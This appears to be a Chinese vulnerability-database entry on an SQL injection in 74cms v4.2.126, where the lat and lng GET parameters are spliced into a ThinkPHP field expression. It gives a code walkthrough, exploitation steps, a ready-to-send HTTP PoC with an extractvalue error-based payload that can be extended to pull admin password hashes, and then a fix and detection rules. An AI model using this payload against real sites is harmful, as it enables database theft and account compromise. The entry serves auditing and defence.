---
id: web-generic-sqli-74cms-jobs-list-tag-lat-lng-field-injection
title: 74cms v4.2.126 前台 jobs_list 标签库 jobs_listTag 把 GET 的 lat/lng 直拼进 $this->field 的地图距离 ROUND 表达式：ThinkPHP字段子句 SQL 注入，extractvalue 报错回显
type: scenario
domain: web
path: web/generic/sqli
technique: 74cms-jobslist-tag-lat-lng-field-sqli
tags:
- web
- php
- thinkphp
- 74cms
- sqli
- field-clause
- taglib
- error-based
- cms
- code-audit
- injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
affected_versions: 74cms v4.2.126（原文标题版本；正文称不升级到最新版亦可用）
verification:
  verified_by: V1381
  verified_at: '2026-12-18T21:53:06+08:00'
  notes: 已对照原文及全部 28 张截图核对：config.php DEFAULT_MODULE/TAGLIB_PRE_LOAD/DEFAULT_FILTER、jobs_list.html 第285行 qscms:jobs_list 标签与 $GET 参数、jobs_listTag.class.php enum 映射与构造函数第122-135行 $this->field 拼接、run() 第355-360行 query('SELECT '.$field.' FROM ('.$sql.') as j ...')、检测登录/need_login_params 分支、where map_x/map_y BETWEEN 浮点化、错误回显 1105:XPATH syntax error '~root@localhost~' 与原文 SQL 全文、修复 floatval 均与原文一致；affected_versions 取原文标题 v4.2.126 并注明正文“不升级到最新版亦可用”，保留。dedup 判 new/related，无同链重复。
url: /docs/web/generic/sqli/web-generic-sqli-74cms-jobs-list-tag-lat-lng-field-injection/
draft: false
kb_aliases:
- 74cms jobs_list SQL 注入
- 74cms jobs_listTag 注入
- jobs_listTag lat lng 注入
- 74cms 地图找工作 SQL 注入
- 74cms 前台通杀 SQL 注入
- ThinkPHP 标签库参数 field 注入
- 74cms v4.2.126 SQL 注入
---

## 一句话结论

74cms（骑士人才系统）v4.2.126 基于 ThinkPHP 3.2.3，前台 `index.php?m=&c=jobs&a=jobs_list` 的视图 `Application/Home/View/default/Jobs/jobs_list.html` 用 `<qscms:jobs_list ... 经度="$GET['lng']" 纬度="$GET['lat']" ... 搜索范围="$GET['range']" ...>` 把外部 GET 参数原样交给标签类 `Application/Common/qscmstag/jobs_listTag.class.php`；`__construct()` 把属性映射为 `$this->params['lng'|'lat'|'range']` 后，在 `intval($range) && $this->params['lat'] && $this->params['lng']` 分支里把 `lat`/`lng` 直接字符串拼进 `$this->field` 的 `ROUND(6378.138*2*ASIN(SQRT(POW(SIN((<lat>*PI()/180-map_y*PI()/180)/2),2)+COS(<lat>*PI()/180)*COS(map_y*PI()/180)*POW(SIN((<lng>*PI()/180-map_x*PI()/180)/2),2)))*1000) AS map_range` 表达式，随后 `run()` 执行 `$model->query('SELECT '.$field.' FROM ('.$sql.') as j ORDER BY map_range asc,refreshtime desc LIMIT '.$list_limit)` → SELECT 字段子句 SQL 注入；把 `lng` 换成 `... AS map_range FROM qs_jobs_search j WHERE (extractvalue(1,concat(0x7e,(SELECT USER()),0x7e))) -- a` 即在 ThinkPHP 报错页回显 `1105:XPATH syntax error: '~root@localhost~'`。

## 原理

- **路由与默认模块**：`index.php?m=&c=jobs&a=jobs_list`。`Application/Common/Conf/config.php` 中 `'DEFAULT_MODULE' => 'Home'`（另有 `'TAGLIB_PRE_LOAD' => 'qscms'`、`'DEFAULT_FILTER' => 'htmlspecialchars,stripslashes,strip_tags'`），`m` 为空 → `Home` 模块；`c=jobs`、`a=jobs_list` → `Home/Controller/JobsController.class.php::jobs_list()`。
- **参数不在控制器里**：`JobsController::jobs_list()` 只按 `citycategory`/`jobcategory` 调 `classifyTag` 并 `$this->display()`，完全不读 `lat`/`lng`——参数是在模板渲染时经 **ThinkPHP 3.2 标签库（taglib）** 进入的。
- **tag 入口**：`jobs_list.html` 第 285 行：
  `<qscms:jobs_list 列表名="jobslist" 搜索类型="$GET['search_type']" ... 经度="$GET['lng']" 纬度="$GET['lat']" 半径="$GET['wa']" 左下经度="$GET['ldLng']" 左下纬度="$GET['ldLat']" 右上经度="$GET['ruLng']" 右上纬度="$GET['ruLat']" 搜索范围="$GET['range']" 检测登录="1"/>`
  标签库驱动约定：第一个是目录名（`qscmstag`），第二个是类名（`jobs_list`），其余属性都是传给标签类的参数；模板直接引 `$GET[...]`，**不经 `I()` 的 `DEFAULT_FILTER`**（引号等原样保留）。
- **参数落进 `$this->params`**：标签类 `Application/Common/qscmstag/jobs_listTag.class.php` 的 `$this->enum` 把中文属性名映射成内部 key：`'经度'=>'lng'`、`'纬度'=>'lat'`、`'半径'=>'wa'`、`'搜索范围'=>'range'`、`'左下经度'=>'ldLng'`、`'左下纬度'=>'ldLat'`、`'右上经度'=>'ruLng'`、`'右上纬度'=>'ruLat'`、`'检测登录'=>'check_login'` 等；
  ```php
  public function __construct($options){
      foreach ($options as $key => $val) {
          $this->params[$this->enum[$key]] = $val;
      }
      $this->field = 'id';
      ...
  }
  ```
  dump 可见 `["经度"]=> string "113.35038"`、`["纬度"]=> string "23.176465"` 被无条件写入 `$this->params`。
- **注入点的形成（构造函数，第 ~122–137 行）**：
  ```php
  $range = $this->params['range'];
  if(intval($range) && $this->params['lat'] && $this->params['lng']){
      $this->params['wa'] = intval($range)*1000;
      $this->range_select = 1;
      $this->field = "id,ROUND(6378.138*2*ASIN(SQRT(POW(SIN((". $this->params['lat']."*PI()/180-map_y*PI()/180)/2),2)+COS(". $this->params['lat']."*PI()/180)*COS(map_y*PI()/180)*POW(SIN((". $this->params['lng']."*PI()/180-map_x*PI()/180)/2),2)))*1000) AS map_range";
      ...
      // where 部分：square_point($lng,$lat,...) 生成 array('between', array(float,float))
  }
  ```
  闸门：`intval($range)` 非零（如 `range=20`）且 `lat`、`lng` 非空——任意非空字符串都算真（如 `lng=113.35038'`）。
  **where 部分是安全的**：走的都是 `square_point()`/`intval()` 转浮点后放进 `array('between', array(...))`（程序打印出来是 `["map_x"]=>array(2){[0]=>"between"[1]=>array(2){[0]=>float(113.1549447633)[1]=>float(113.5458152367)}}`）；但 `$this->field` 这条**字段表达式**里 `lat` 出现两次、`lng` 出现一次，全是字符串直拼。
- **执行（`run()` 第 ~355–365 行）**：`run()` 又用同样的拼接重新算 `$field`：
  ```php
  if(intval($range) && $this->params['lat'] && $this->params['lng']){
      $sql = $model->Table($db_pre.$this->mod)->where($this->where)->join($this->join)->select(false);
      $field = "id,ROUND(6378.138*2*ASIN(SQRT(POW(SIN((". $this->params['lat']."*PI()/180-map_y*PI()/180)/2),2)+COS(". $this->params['lat']."*PI()/180)*COS(map_y*PI()/180)*POW(SIN((". $this->params['lng']."*PI()/180-map_x*PI()/180)/2),2)))*1000) AS map_range";
      $jobs_list = $model->query('SELECT '.$field.' FROM ('.$sql.') as j ORDER BY map_range asc,refreshtime desc LIMIT '.$list_limit);
  }
  ```
  外层于是拼成 `SELECT <field> FROM (SELECT ... FROM qs_jobs_search WHERE map_x BETWEEN ... AND map_y BETWEEN ...) as j ORDER BY map_range asc,refreshtime desc LIMIT 0,15`。`lng` 原上下文是 `POW(SIN((` + LNG + `*PI()/180-map_x*PI()/180)/2),2)))*1000) AS map_range`：在 lng 值里自补括号闭合 `POW/SIN`，再写 `AS map_range FROM qs_jobs_search j WHERE (<注入>) -- a`，`-- a`（`--` 后带空格）注释掉余下模板与框架尾部。
- **注入结果（原文报错页）**：
  `1105:XPATH syntax error: '~root@localhost~' [ SQL语句 ] : SELECT \`id\`,ROUND(6378.138*2*ASIN(SQRT(POW(SIN((23.176465*PI()/180-map_y*PI()/180)/2),2)+COS(23.176465*PI()/180)*COS(map_y*PI()/180)*POW(SIN((113.35038* PI() / 180 - map_x * PI() / 180) / 2),2)))* 1000) AS map_range FROM qs_jobs_search j WHERE (extractvalue (1,concat(0x7e,(SELECT USER()),0x7e))) -- a*PI()/180-map_x*PI()/180)/2),2)))*1000) AS map_range FROM qs_jobs_search j WHERE \`map_x\` BETWEEN 113.1549447633 AND 113.5458152367 AND \`map_y\` BETWEEN 22.996801971345 AND 23.356128028655 ORDER BY map_range asc,refreshtime desc LIMIT 0,15`
- **两个前提（登录 + 有数据）**：
  - `run()` 里 `if($this->params['check_login']==1 && C('qscms_jobs_search_login')==1 && !C('visitor')){ ... $jobs_search_num = intval(C('qscms_jobs_search_num_login')); ... $pageSize = ...; }`：模板把 `检测登录="1"` 写死，未登录访客会进该分支被压 `$pageSize`，接着 `if($pageSize != $this->space_size)` 成立 → 遍历 `$this->params`，只要 `lng`/`lat`/`range` 等命中 `$need_login_params` 就 `unset($this->where); $this->where['id']=0; $hidden_all_result=1; break;` → 后面 `count('id')` 得 0 → 不会进入注入分支。所以原文强调“一定要登录”。
  - `if($result['total'] = $model->Table(...)->where($this->where)->join(...)->count('id')){ ... 注入分支 }` 要求按 where（`map_x`/`map_y BETWEEN`）至少能查到 1 条职位记录，否则也不执行 `query()`。原文测试环境因此先造数据：企业会员填企业资料（`company&a=com_info`，勾选“修改联系方式同步到职位”）→ `Company&a=jobs_add` 发一条职位 → 注册普通会员并登录前台。
- **合法坐标从哪来（实战）**：`jobs_list` 页有“地图找工作”，选点确认后页面自己会发带合法坐标的 URL：`...&c=jobs&a=jobs_list&lng=113.35038&lat=23.176465&ldLng=...&ldLat=...&ruLng=...&ruLat=...&range=20`；职位详情页 JS 里的 `new BMap.Point(113.35038, 23.176465)`（x=经度、y=纬度）也可直接抄。拿到格式后 `lat`/`lng` 都可接着注入（原文：“lat lng 字段都可以正常的进行注入”）。

## 触发条件

- 目标为 74cms v4.2.126（原文称不升级到最新版亦可利用）ThinkPHP 3.2.3 版本，存在 `Application/Common/qscmstag/jobs_listTag.class.php` 的 `$this->field` 拼接。
- 可访问前台 `index.php?m=&c=jobs&a=jobs_list`；`range` 为 `intval()` 非零的数（如 20），`lat`/`lng` 可控且非空。
- 已登录的普通会员会话：未登录访客在 `qscms_jobs_search_login` 开启时会被 `$pageSize != $this->space_size` 分支把 `where` 置成 `id=0`，`count('id')` 为 0，不进注入分支。
- 按 `map_x`/`map_y BETWEEN` 至少能查到 1 条职位记录（否则 `count` 为 0）。
- 需要 MySQL 报错回显（TP 调试页）做 `extractvalue`/`updatexml` 报错注入；关闭回显则报错方案失效。

## 利用步骤

1. 复现环境：74cms v4.2.126 源码部署；制造数据——企业会员在 `index.php?m=&c=company&a=com_info` 填企业资料并勾“修改联系方式同步到职位”，到 `index.php?m=&c=Company&a=jobs_add` 发一条职位；注册普通会员并登录前台。
2. 取合法坐标：在 `jobs_list` 页点“地图找工作”选点确认，复制浏览器里自动生成的带 `lng/lat/range` 的 URL；或用职位详情页 `new BMap.Point(x, y)` 的数值。
3. 构造闭合：把 `lng` 值换成 `113.35038* PI() / 180 - map_x *PI() / 180) / 2),2)))* 1000) AS map_range FROM qs_jobs_search j WHERE (extractvalue (1,concat(0x7e,(SELECT USER()), 0x7e))) -- a`（`-- ` 后必须有空格），URL 编码后发送。
4. 看到 `1105:XPATH syntax error: '~root@localhost~'` 即成功；把 `SELECT USER()` 换成 `database()`、`group_concat(table_name)`、`qs_admin` 密码等子查询逐次取值。
5. `lat` 是等价注入点（同一表达式里出现两次）；`range` 保持数字即可。

## PoC

```http
GET /index.php?m=&c=jobs&a=jobs_list&lat=23.176465&range=20&lng=113.35038*%20PI()%20/%20180%20-%20map_x%20*%20PI()%20/%20180)%20/%202),2)))*%201000)%20AS%20map_range%20FROM%20qs_jobs_search%20j%20WHERE%20(extractvalue%20(1,concat(0x7e,(SELECT%20USER()),0x7e)))%20--%20a HTTP/1.1
Host: <target>
Cookie: <普通会员会话>
```

`lng` 解码后（原文 Payload）：

```text
113.35038* PI() / 180 - map_x *PI() / 180) / 2),2)))* 1000) AS map_range FROM qs_jobs_search j WHERE (extractvalue (1,concat(0x7e,(SELECT USER()), 0x7e))) -- a
```

回显（原文）：

```text
1105:XPATH syntax error: '~root@localhost~' [ SQL语句 ] : SELECT `id`,ROUND(6378.138*2*ASIN(SQRT(POW(SIN((23.176465*PI()/180-map_y*PI()/180)/2),2)+COS(23.176465*PI()/180)*COS(map_y*PI()/180)*POW(SIN((113.35038* PI() / 180 - map_x * PI() / 180) / 2),2)))* 1000) AS map_range FROM qs_jobs_search j WHERE (extractvalue (1,concat(0x7e,(SELECT USER()),0x7e))) -- a*PI()/180-map_x*PI()/180)/2),2)))*1000) AS map_range FROM qs_jobs_search j WHERE `map_x` BETWEEN 113.1549447633 AND 113.5458152367 AND `map_y` BETWEEN 22.996801971345 AND 23.356128028655 ORDER BY map_range asc,refreshtime desc LIMIT 0,15
```

## 变体与关联

- 同类 sink（坐标参数拼进 ThinkPHP field 表达式）：[[web-generic-sqli-tpshop-home-api-shop-field-longitude-union]]（TPshop 前台 api 的 longitude/latitude → `field()` 表达式 → UNION 回显）；框架层 [[web-generic-sqli-thinkphp32-query-builder-keyword-methods-injection]]（TP 3.2.3 `table/field/alias/join/...` 直拼）、[[web-generic-sqli-thinkphp32-aggregate-setinc-param-injection]]。
- 同产品其它注入面：[[web-generic-sqli-74cms-thinkphp-match-operator-against-quote-injection]]（v4.2.126 where 数组 `match*` 运算符 `AGAINST ("$str")` 双引号拼接）、[[web-generic-sqli-74cms-admin-category-edit-color-id]]（后台 admin_category `id` 注入）；同厂系 [[web-generic-sqli-qishicms-jobfairol-resumelist-keyword-double-urldecode]]（SE 版 keyword 双重 URL 解码 → MATCH AGAINST）。
- 变体：`lat` 与 `lng` 同被直接拼进表达式（`lat` 在 `SIN`、`COS` 两处），可互换/同时注入；`range` 必须过 `intval()`；换成普通会员登录、库里先有至少一条匹配职位是本条的硬前提；原文只演示 `extractvalue` 报错注入，报错回显关闭时可考虑改时间盲注（原文未演示，需自行验证）。
- 审计要点：ThinkPHP 标签库类 `__construct($options)` 里来自模板 `$GET[...]` 的参数进入 `$this->field` 等 SQL 片段的位置；where 数组值若被 `square_point()` 之类 float 化则安全，field/order 直拼就是注入。

## 检测与防御

- 修复（原文补丁）：`$this->field = "id,ROUND(6378.138*2*ASIN(SQRT(POW(SIN((".floatval($this->params['lat'])."*PI()/180-map_y*PI()/180)/2),2)+COS(".floatval($this->params['lat'])."*PI()/180)*COS(map_y*PI()/180)*POW(SIN((".floatval($this->params['lng'])."*PI()/180-map_x*PI()/180)/2),2)))*1000) AS map_range";`——构造函数和 `run()` 两处都要 `floatval()` 强转；更彻底的是坐标值用参数绑定/`is_numeric` 校验后再拼，绝不让请求参数进入 `field()` 表达式。
- 检测：`m=&c=jobs&a=jobs_list` 请求的 `lat`/`lng`/`range` 出现非数字字符（引号、括号、`PI()`、`extractvalue`、`updatexml`、`AS map_range`、`FROM qs_jobs_search`）；报错页出现 `1105:XPATH syntax error` 或 SQL 中 `POW(SIN((...` 后紧跟 `WHERE` 子句；WAF 对该路由参数做数值类型校验。
- 防守侧：关闭生产环境 `APP_DEBUG`/数据库报错回显；数据库账号最小权限；升级到修复版本。
